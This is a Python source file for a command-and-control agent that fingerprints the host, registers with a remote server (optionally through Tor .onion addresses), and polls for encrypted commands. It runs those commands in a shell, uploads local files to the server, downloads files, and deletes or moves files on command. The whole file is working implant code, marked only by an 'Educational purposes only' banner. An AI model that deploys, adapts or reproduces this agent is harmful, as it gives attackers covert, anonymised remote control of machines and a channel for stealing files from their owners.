#!/usr/bin/env python3
"""
C2 Agent Client - Professional Command & Control Agent
Connects to the C2 server and executes commands
"""

import os
import sys
import time
import json
import uuid
import platform
import subprocess
import requests
import shutil
import socket
from datetime import datetime
from urllib.parse import urlsplit
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    import base64
except ImportError:
    print("[!] cryptography library not found. Running without E2E encryption.")
    AESGCM = None

try:
    from torv3 import TorClient, TorError, TorStreamError
    from torv3.directory import parse_http_response
    from torv3.transport import CircuitStream, TLSStream
    TORV3_AVAILABLE = True
except ImportError:
    print("[!] torv3 library not found. .onion C2 servers will not work.")
    TORV3_AVAILABLE = False


# =============================================================================
# Configuration - edit these values to configure the agent
# =============================================================================

# Server Configuration
SERVER_URL = "http://127.0.0.1:8000"
AGENT_UUID = ""  # Leave empty to reuse the saved UUID or generate a new one

# Timing Configuration (in seconds)
HEARTBEAT_INTERVAL = 10
COMMAND_TIMEOUT = 30

# Language Configuration (en or es)
LANGUAGE = "en"

# Logging Configuration
LOG_LEVEL = "INFO"
LOG_FILE = ""

# Retry Configuration
MAX_RETRIES = 3
RETRY_DELAY = 5

# E2E Encryption Key (32 bytes base64 encoded) - leave empty to disable encryption
ENCRYPTION_KEY = ""

# Tor Configuration - used when SERVER_URL is a .onion address
TOR_TIMEOUT = 120                 # per-operation budget in seconds (onion circuits are slow)
TOR_MAX_RESPONSE_BYTES = 64 * 1024 * 1024

# File that stores the agent UUID between runs
UUID_FILE = ".agent_uuid"

# Package managers probed on PATH, in detection order, for broadcast targeting.
# The first binary found wins, so put the more specific ones first.
PACKAGE_MANAGERS = (
    ('apt', ('apt-get',)),
    ('dnf', ('dnf',)),
    ('yum', ('yum',)),
    ('zypper', ('zypper',)),
    ('pacman', ('pacman',)),
    ('apk', ('apk',)),
    ('emerge', ('emerge',)),
    ('xbps', ('xbps-install',)),
    ('nix', ('nix-env',)),
)


# Language translations
TRANSLATIONS = {
    'en': {
        'banner': 'C2 Agent - Professional Command & Control',
        'server': 'Server',
        'starting': 'Starting agent...',
        'registered': 'Agent registered successfully',
        'uuid': 'UUID',
        'hostname': 'Hostname',
        'platform': 'Platform',
        'active': 'Agent is now active. Press Ctrl+C to stop.',
        'received_commands': 'Received {count} pending command(s)',
        'executing': 'Executing: {command}',
        'executed': 'Command executed',
        'failed': 'Command failed',
        'result_submitted': 'Result submitted for command {id}',
        'registration_failed': 'Registration failed',
        'heartbeat_failed': 'Heartbeat failed',
        'stopped': 'Agent stopped by user',
        'error': 'Error',
    },
    'es': {
        'banner': 'Agente C2 - Comando y Control Profesional',
        'server': 'Servidor',
        'starting': 'Iniciando agente...',
        'registered': 'Agente registrado exitosamente',
        'uuid': 'UUID',
        'hostname': 'Nombre del Host',
        'platform': 'Plataforma',
        'active': 'El agente está activo. Presiona Ctrl+C para detener.',
        'received_commands': 'Recibidos {count} comando(s) pendiente(s)',
        'executing': 'Ejecutando: {command}',
        'executed': 'Comando ejecutado',
        'failed': 'Comando fallido',
        'result_submitted': 'Resultado enviado para comando {id}',
        'registration_failed': 'Registro fallido',
        'heartbeat_failed': 'Latido fallido',
        'stopped': 'Agente detenido por el usuario',
        'error': 'Error',
    }
}


def get_translation(key: str, lang: str = None, **kwargs) -> str:
    """Get translated string"""
    if lang is None:
        lang = LANGUAGE

    translation = TRANSLATIONS.get(lang, TRANSLATIONS['en']).get(key, key)

    if kwargs:
        return translation.format(**kwargs)

    return translation


def t(key: str, **kwargs) -> str:
    """Shorthand for get_translation"""
    return get_translation(key, **kwargs)


class HttpResponse:
    """Minimal requests-like response wrapping a torv3 result dict."""

    def __init__(self, result):
        self.status_code = int(result.get("status") or 0)
        self.headers = result.get("headers") or {}
        self.content = result.get("body") or b""
        self.text = self.content.decode("utf-8", errors="replace")
        self.url = result.get("url", "")

    def json(self):
        return json.loads(self.text)

    def iter_content(self, chunk_size=8192):
        for start in range(0, len(self.content), chunk_size):
            yield self.content[start:start + chunk_size]


if TORV3_AVAILABLE:
    class TorHTTPClient(TorClient):
        """torv3 client that can also send POST requests.

        torv3 1.0 hardcodes an HTTP GET request line in
        ``TorClient._http_exchange``, so this subclass replaces that method with
        the same circuit/stream read loop while honouring the method, body and
        content headers passed to ``call()``.
        """

        method = "GET"
        body = None
        extra_headers = {}

        def call(self, method, url, body=None, headers=None, timeout=45.0,
                 max_bytes=8 * 1024 * 1024):
            self.method = method.upper()
            self.body = body
            self.extra_headers = headers or {}
            try:
                return self._request_once(
                    url,
                    allow_clearnet=False,
                    timeout=timeout,
                    max_bytes=max_bytes,
                    client_auth_key=None,
                )
            finally:
                self.method = "GET"
                self.body = None
                self.extra_headers = {}

        def _http_exchange(self, circuit, stream_id, host, port, path, timeout,
                           max_bytes, tls):
            default_port = 443 if tls else 80
            authority = host + ("" if port == default_port else f":{port}")
            lines = [
                f"{self.method} {path} HTTP/1.0",
                f"Host: {authority}",
                "User-Agent: torv3-python/1.0",
                "Accept: */*",
                "Accept-Encoding: identity",
                "Connection: close",
            ]
            lines.extend(f"{key}: {value}" for key, value in self.extra_headers.items())
            if self.body is not None:
                lines.append(f"Content-Length: {len(self.body)}")
            raw_request = ("\r\n".join(lines) + "\r\n\r\n").encode() + (self.body or b"")

            stream = CircuitStream(circuit, stream_id)
            tls_stream = None
            if tls:
                tls_stream = TLSStream(stream, host, verify=not host.endswith(".onion"),
                                       timeout=timeout)
                tls_stream.write(raw_request)
            else:
                circuit.send_data(stream_id, raw_request)

            deadline = time.monotonic() + timeout
            raw = bytearray()
            while time.monotonic() < deadline:
                remaining = max(0.5, deadline - time.monotonic())
                try:
                    if tls_stream is not None:
                        chunk = tls_stream.read(remaining)
                    else:
                        chunk = circuit.read_stream_data(stream_id, remaining)
                except TorStreamError:
                    break
                if not chunk:
                    continue
                raw += chunk
                if len(raw) > max_bytes:
                    raise TorError(f"Response exceeds the {max_bytes}-byte limit")
                if b"\r\n\r\n" in raw:
                    parsed = parse_http_response(bytes(raw))
                    length = (parsed["headers"].get("content-length") or [None])[0]
                    if length is not None and len(parsed["body"]) >= int(length):
                        break
                    encoding = (parsed["headers"].get("transfer-encoding") or [""])[0]
                    if "chunked" in encoding.lower() and raw.endswith(b"0\r\n\r\n"):
                        break

            if tls_stream is not None:
                tls_stream.close()
            circuit.close_stream(stream_id)
            return parse_http_response(bytes(raw))


class AgentHTTP:
    """HTTP client for the C2 server.

    Uses ``requests`` for normal URLs and the torv3 client for ``.onion``
    addresses, so C2 traffic never leaves the Tor network in that case.
    """

    def __init__(self, timeout=10):
        self.timeout = timeout
        self._tor = None

    @staticmethod
    def is_onion(url):
        host = urlsplit(url).hostname or ""
        return host.lower().endswith(".onion")

    def _tor_client(self):
        if not TORV3_AVAILABLE:
            raise RuntimeError(
                "torv3 is required for .onion servers: "
                "pip install git+https://github.com/NoxCreations/torv3py.git"
            )
        if self._tor is None:
            print("[i] Building Tor circuits through torv3...")
            self._tor = TorHTTPClient.create()
        return self._tor

    @staticmethod
    def _encode_body(url, json=None, data=None, files=None):
        """Build the request body and content headers with requests' encoders."""
        prepared = requests.Request(
            "POST", url, json=json, data=data, files=files
        ).prepare()
        headers = {}
        content_type = prepared.headers.get("Content-Type")
        if content_type:
            headers["Content-Type"] = content_type
        return prepared.body, headers

    def request(self, method, url, timeout=None, json=None, data=None,
                files=None, stream=False):
        timeout = timeout or self.timeout

        if not self.is_onion(url):
            return requests.request(
                method, url, timeout=timeout, json=json, data=data,
                files=files, stream=stream
            )

        if method.upper() == "POST":
            body, headers = self._encode_body(url, json=json, data=data, files=files)
        else:
            body, headers = None, {}

        result = self._tor_client().call(
            method,
            url,
            body=body,
            headers=headers,
            timeout=max(timeout, TOR_TIMEOUT),
            max_bytes=TOR_MAX_RESPONSE_BYTES,
        )
        return HttpResponse(result)

    def get(self, url, **kwargs):
        return self.request("GET", url, **kwargs)

    def post(self, url, **kwargs):
        return self.request("POST", url, **kwargs)


class C2Agent:
    def __init__(self, server_url=None, agent_uuid=None, encryption_key=None):
        """
        Initialize C2 Agent
        """
        # Values come from the configuration block at the top of this file
        self.server_url = (server_url or SERVER_URL).rstrip('/')
        self.agent_uuid = agent_uuid or AGENT_UUID or self._load_uuid() or str(uuid.uuid4())
        self.heartbeat_interval = HEARTBEAT_INTERVAL
        self.command_timeout = COMMAND_TIMEOUT
        self.registered = False

        # Routes C2 traffic through torv3 when the server is a .onion address
        self.http = AgentHTTP()
        if self.http.is_onion(self.server_url):
            print("[i] .onion server - C2 traffic will be routed through Tor")
        
        # Encryption
        encryption_key = encryption_key or ENCRYPTION_KEY
        self.encryption_key = encryption_key

        self.aesgcm = None
        if encryption_key and AESGCM:
            try:
                # Key must be 16, 24, or 32 bytes
                key_bytes = base64.b64decode(encryption_key)
                print(f"[i] Encryption key loaded ({len(key_bytes)} bytes)")
                self.aesgcm = AESGCM(key_bytes)
                print(f"[✓] E2E Encryption enabled (AES-GCM)")
            except Exception as e:
                print(f"[!] Encryption Initialization Error: {e}")
                print(f"[!] Key was: {encryption_key[:5]}...{encryption_key[-5:]}")
        else:
            if not encryption_key:
                print("[!] ENCRYPTION_KEY is empty. Running without E2E encryption.")
            if not AESGCM:
                print("[!] cryptography library missing. Running without E2E encryption.")
        
        # Agent information
        self.hostname = platform.node()
        self.platform = f"{platform.system()} {platform.release()}"
        self.distro = self.get_distro()
        self.distro_version = self.get_distro_version()
        self.distro_family = self.get_distro_family()
        self.package_manager = self.get_package_manager()
        self.kernel_version = platform.release().lower()
        self.init_system = self.get_init_system()
        self.container = self.get_container()
        self.architecture = platform.machine()
        
    def get_public_ip(self):
        """Try to get the public IP address"""
        try:
            response = requests.get('https://api.ipify.org?format=json', timeout=5)
            if response.status_code == 200:
                return response.json().get('ip')
        except Exception:
            pass
        return None

    def read_os_release(self):
        """Parse /etc/os-release into a dict (empty when the file is absent)."""
        info = {}
        try:
            with open('/etc/os-release', 'r') as f:
                for line in f:
                    key, _, value = line.strip().partition('=')
                    if key and value:
                        info[key] = value.strip('"\'')
        except OSError:
            pass
        return info

    def get_distro(self):
        """Normalized distro id used for targeted broadcasts (ubuntu, debian, ...)."""
        os_release = self.read_os_release()
        distro = os_release.get('ID', '')
        if not distro:
            distro = 'linux' if platform.system() == 'Linux' else platform.system()
        return distro.lower()

    def get_distro_family(self):
        """Distro family from os-release (ID_LIKE), used for family broadcasts.

        Debian/Ubuntu/Kali all report ``debian``, Fedora/RHEL report
        ``rhel fedora``. Distros without ID_LIKE (Arch, Alpine, ...) fall back
        to their own id so a family filter still matches them.
        """
        family = self.read_os_release().get('ID_LIKE', '').strip().lower()
        if not family:
            family = self.distro
        return ' '.join(family.split())

    def get_package_manager(self):
        """Detect the native package manager available on PATH."""
        if platform.system() != 'Linux':
            return None
        for name, binaries in PACKAGE_MANAGERS:
            if any(shutil.which(binary) for binary in binaries):
                return name
        return None

    def get_distro_version(self):
        """VERSION_ID from os-release (22.04, 12, ...)."""
        return self.read_os_release().get('VERSION_ID', '').strip().lower()

    def get_init_system(self):
        """Detect the init system so commands can target systemd/openrc hosts."""
        system = platform.system()
        if system == 'Darwin':
            return 'launchd'
        if system != 'Linux':
            return None
        if os.path.isdir('/run/systemd/system'):
            return 'systemd'
        if os.path.exists('/sbin/openrc') or shutil.which('rc-service'):
            return 'openrc'
        if os.path.isdir('/etc/runit') or os.path.exists('/sbin/runit'):
            return 'runit'
        if os.path.isdir('/run/s6') or shutil.which('s6-svscan'):
            return 's6'
        if os.path.exists('/sbin/init'):
            return 'sysvinit'
        return 'unknown'

    def get_container(self):
        """Detect whether the agent runs inside a container."""
        try:
            if os.path.exists('/.dockerenv'):
                return 'docker'
            if os.path.exists('/run/.containerenv'):
                return 'podman'
            with open('/proc/1/cgroup', 'r') as f:
                cgroups = f.read().lower()
            for marker in ('kubepods', 'docker', 'podman', 'lxc', 'containerd'):
                if marker in cgroups:
                    return marker
        except OSError:
            pass
        return None

    def get_metadata(self):
        """Collect system metadata"""
        try:
            return {
                'cpu': platform.processor() or 'Unknown',
                'python_version': platform.python_version(),
                'user': os.getenv('USERNAME') or os.getenv('USER') or 'Unknown',
                'os_version': platform.version(),
                'distro_version': self.read_os_release().get('VERSION_ID', ''),
                'internal_ip': socket.gethostbyname(socket.gethostname()) if hasattr(socket, 'gethostbyname') else 'Unknown'
            }
        except Exception as e:
            return {'error': str(e)}
    
    def _load_uuid(self, uuid_file=UUID_FILE):
        """Read the agent UUID saved by a previous run, if any."""
        try:
            if os.path.exists(uuid_file):
                with open(uuid_file, 'r') as f:
                    return f.read().strip() or None
        except Exception as e:
            print(f"[!] Could not read UUID from {uuid_file}: {e}")
        return None

    def _persist_uuid(self, uuid_file=UUID_FILE):
        """Save the agent UUID so it survives restarts."""
        try:
            with open(uuid_file, 'w') as f:
                f.write(f'{self.agent_uuid}\n')
        except Exception as e:
            print(f"[!] Could not persist UUID to {uuid_file}: {e}")

    def register(self):
        """Register agent with C2 server"""
        try:
            payload = {
                'uuid': self.agent_uuid,
                'hostname': self.hostname,
                'ip_address': self.get_public_ip(),
                'platform': self.platform,
                'distro': self.distro,
                'distro_version': self.distro_version,
                'distro_family': self.distro_family,
                'package_manager': self.package_manager,
                'kernel_version': self.kernel_version,
                'init_system': self.init_system,
                'container': self.container,
                'architecture': self.architecture,
                'metadata': self.get_metadata(),
            }

            response = self.http.post(
                f"{self.server_url}/api/c2/agents/register",
                json=payload,
                timeout=10
            )

            if response.status_code == 200:
                data = response.json()
                # Server may return a UUID (e.g. if it was assigned server-side)
                server_uuid = data.get('agent', {}).get('uuid')
                if server_uuid:
                    self.agent_uuid = server_uuid
                self.registered = True
                # Persist UUID so the next run reconnects to the same agent record
                self._persist_uuid()
                print(f"[✓] Agent registered successfully")
                print(f"[i] UUID: {self.agent_uuid}")
                print(f"[i] Hostname: {self.hostname}")
                print(f"[i] Platform: {self.platform}")
                print(
                    f"[i] Distro: {self.distro} {self.distro_version} "
                    f"(family: {self.distro_family}, "
                    f"pkg: {self.package_manager or 'unknown'}, "
                    f"init: {self.init_system or 'unknown'}, "
                    f"container: {self.container or 'none'})"
                )
                return True
            else:
                print(f"[✗] Registration failed: {response.status_code}")
                print(f"[i] Response: {response.text}")
                return False

        except Exception as e:
            print(f"[✗] Registration error: {e}")
            return False
    
    def heartbeat(self):
        """Send heartbeat and get pending commands"""
        try:
            response = self.http.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/heartbeat",
                timeout=10
            )
            
            if response.status_code == 200:
                data = response.json()
                commands = data.get('commands', [])
                
                # Decrypt commands if encryption is enabled
                if commands:
                    for cmd in commands:
                        is_enc = cmd.get('is_encrypted')
                        # Handle potential 1/0 or "1"/"0" from server
                        is_enc = str(is_enc).lower() in ('true', '1', 'yes')
                        
                        if is_enc:
                            if not self.aesgcm:
                                print(f"[!] Received encrypted command {cmd['id']} but encryption is not configured!")
                                cmd['command'] = f"Error: Encryption not configured on agent."
                                continue
                                
                            try:
                                # Data is base64(iv + ciphertext + tag)
                                data = base64.b64decode(cmd['command'])
                                iv = data[:12]
                                ciphertext = data[12:]
                                decrypted = self.aesgcm.decrypt(iv, ciphertext, None).decode()
                                cmd['command'] = decrypted
                                print(f"[✓] Decrypted command {cmd['id']}")
                            except Exception as e:
                                print(f"[!] Failed to decrypt command {cmd['id']}: {e}")
                                cmd['command'] = f"Decryption Error: {e}"
                
                if commands:
                    print(f"[i] Received {len(commands)} pending command(s)")
                    
                return commands
            else:
                print(f"[!] Heartbeat failed: {response.status_code}")
                return []
                
        except Exception as e:
            print(f"[!] Heartbeat error: {e}")
            return []
    
    def execute_command(self, command_text):
        """Execute a shell command"""
        if command_text.startswith("Decryption Error"):
            return {'output': command_text, 'status': 'failed'}
            
        try:
            print(f"[>] Executing: {command_text}")
            
            # Execute command
            result = subprocess.run(
                command_text,
                shell=True,
                capture_output=True,
                text=True,
                timeout=self.command_timeout
            )
            
            output = result.stdout + result.stderr
            status = 'executed' if result.returncode == 0 else 'failed'
            
            print(f"[✓] Command {status}")
            
            return {
                'output': output or 'Command executed with no output',
                'status': status
            }
            
        except subprocess.TimeoutExpired:
            return {
                'output': f'Command execution timed out ({self.command_timeout}s)',
                'status': 'failed'
            }
        except Exception as e:
            return {
                'output': f'Error executing command: {str(e)}',
                'status': 'failed'
            }
    
    def submit_result(self, command_id, output, status):
        """Submit command execution result to server"""
        try:
            # Encrypt output if encryption is enabled
            is_encrypted = False
            if self.aesgcm:
                try:
                    iv = os.urandom(12)
                    ciphertext = self.aesgcm.encrypt(iv, output.encode(), None)
                    # Payload is base64(iv + ciphertext + tag)
                    output = base64.b64encode(iv + ciphertext).decode()
                    is_encrypted = True
                except Exception as e:
                    print(f"[!] Failed to encrypt result: {e}")
            
            payload = {
                'output': output,
                'status': status,
                'is_encrypted': is_encrypted
            }
            
            response = self.http.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/commands/{command_id}/result",
                json=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                print(f"[✓] Result submitted for command {command_id}")
                return True
            else:
                print(f"[!] Failed to submit result: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"[!] Error submitting result: {e}")
            return False

    def download_file(self, file_uuid, local_name):
        """Download a file from the server"""
        try:
            print(f"[>] Downloading file: {local_name} ({file_uuid})")
            
            response = self.http.get(
                f"{self.server_url}/api/c2/files/download/{file_uuid}",
                stream=True,
                timeout=30
            )
            
            if response.status_code == 200:
                with open(local_name, 'wb') as f:
                    for chunk in response.iter_content(chunk_size=8192):
                        f.write(chunk)
                print(f"[✓] File downloaded: {local_name}")
                return True, f"File downloaded successfully to {local_name}"
            else:
                print(f"[✗] Failed to download file: {response.status_code}")
                return False, f"Failed to download file (HTTP {response.status_code})"
        except Exception as e:
            print(f"[!] Download error: {e}")
            return False, f"Download error: {str(e)}"

    def upload_file(self, command_id, local_path):
        """Upload a file to the server"""
        try:
            if not os.path.exists(local_path):
                return False, f"File not found: {local_path}"

            print(f"[>] Uploading file: {local_path}")
            
            with open(local_path, 'rb') as f:
                files = {'file': f}
                data = {'command_id': command_id}
                
                response = self.http.post(
                    f"{self.server_url}/api/c2/agents/{self.agent_uuid}/files/upload",
                    files=files,
                    data=data,
                    timeout=60 # Larger timeout for uploads
                )
            
            if response.status_code == 200:
                print(f"[✓] File uploaded: {local_path}")
                return True, f"File {local_path} uploaded successfully"
            else:
                print(f"[✗] Failed to upload file: {response.status_code}")
                return False, f"Failed to upload file (HTTP {response.status_code})"
        except Exception as e:
            print(f"[!] Upload error: {e}")
            return False, f"Upload error: {str(e)}"
    
    def fs_list(self, path):
        """List directory contents as JSON"""
        try:
            if not path or path == ".":
                path = os.getcwd()
            
            items = []
            for item in os.listdir(path):
                full_path = os.path.join(path, item)
                is_dir = os.path.isdir(full_path)
                try:
                    stat = os.stat(full_path)
                    items.append({
                        'name': item,
                        'is_dir': is_dir,
                        'size': stat.st_size if not is_dir else 0,
                        'modified': stat.st_mtime,
                    })
                except Exception:
                    items.append({
                        'name': item,
                        'is_dir': is_dir,
                        'size': 0,
                        'modified': 0,
                    })
            
            return True, json.dumps({
                'path': os.path.abspath(path),
                'items': items
            })
        except Exception as e:
            return False, str(e)

    def fs_action(self, action, args):
        """Execute a file system action (delete, move, etc)"""
        try:
            if action == "DELETE":
                path = args[0]
                if os.path.isdir(path):
                    import shutil
                    shutil.rmtree(path)
                else:
                    os.remove(path)
                return True, f"Deleted {path}"
            
            elif action == "MOVE":
                src, dst = args[0], args[1]
                import shutil
                shutil.move(src, dst)
                return True, f"Moved {src} to {dst}"
            
            elif action == "COPY":
                src, dst = args[0], args[1]
                import shutil
                if os.path.isdir(src):
                    shutil.copytree(src, dst)
                else:
                    shutil.copy2(src, dst)
                return True, f"Copied {src} to {dst}"
            
            elif action == "MKDIR":
                path = args[0]
                os.makedirs(path, exist_ok=True)
                return True, f"Created directory {path}"
                
            return False, f"Unknown FS action: {action}"
        except Exception as e:
            return False, str(e)
    
    def run(self):
        """Main agent loop"""
        print("=" * 60)
        print("C2 Agent - Educational purposes only!")
        print("=" * 60)
        print(f"[i] Server: {self.server_url}")
        print(f"[i] Starting agent...")
        print()
        
        # Register with server
        if not self.register():
            print("[✗] Failed to register. Exiting.")
            return
        
        print()
        print("[i] Agent is now active. Press Ctrl+C to stop.")
        print("-" * 60)
        
        try:
            while True:
                # Send heartbeat and get commands
                commands = self.heartbeat()
                
                # Execute each command
                for cmd in commands:
                    command_id = cmd['id']
                    command_text = cmd['command'].strip()
                    parts = command_text.split(' ')
                    base_cmd = parts[0]
                    
                    # Specialized command handling
                    if base_cmd == "DOWNLOAD_FILE":
                        # Format: DOWNLOAD_FILE [file_uuid] [local_name]
                        if len(parts) >= 3:
                            file_uuid = parts[1]
                            local_name = parts[2]
                            success, message = self.download_file(file_uuid, local_name)
                            self.submit_result(command_id, message, 'executed' if success else 'failed')
                        else:
                            self.submit_result(command_id, "Malformed DOWNLOAD_FILE command", 'failed')
                    
                    elif base_cmd == "UPLOAD_FILE":
                        # Format: UPLOAD_FILE [local_path]
                        if len(parts) >= 2:
                            local_path = command_text.split(' ', 1)[1]
                            print(f"[>] Action: UPLOAD_FILE {local_path}")
                            success, message = self.upload_file(command_id, local_path)
                            if not success:
                                self.submit_result(command_id, message, 'failed')
                        else:
                            self.submit_result(command_id, "Malformed UPLOAD_FILE command", 'failed')
                            
                    elif base_cmd == "FS_LIST":
                        # Format: FS_LIST [path]
                        path = command_text.split(' ', 1)[1] if len(parts) > 1 else "."
                        print(f"[>] Action: FS_LIST {path}")
                        success, result = self.fs_list(path)
                        self.submit_result(command_id, result, 'executed' if success else 'failed')

                    elif base_cmd.startswith("FS_"):
                        # Format: FS_[ACTION] [args...]
                        action = base_cmd[3:] # Get ACTION (DELETE, MOVE, etc)
                        args = parts[1:]
                        print(f"[>] Action: FS_{action} {' '.join(args)}")
                        success, result = self.fs_action(action, args)
                        self.submit_result(command_id, result, 'executed' if success else 'failed')
                    else:
                        # Standard shell command
                        result = self.execute_command(command_text)
                        
                        # Submit result
                        self.submit_result(
                            command_id,
                            result['output'],
                            result['status']
                        )
                    
                    print()
                
                # Wait before next heartbeat
                time.sleep(self.heartbeat_interval)
                
        except KeyboardInterrupt:
            print("\n")
            print("[i] Agent stopped by user")
            print("=" * 60)


def main():
    """Main entry point"""
    server_url = SERVER_URL

    # CLI argument overrides the server URL
    if len(sys.argv) > 1:
        server_url = sys.argv[1]

    agent = C2Agent(server_url)
    agent.run()


if __name__ == "__main__":
    main()
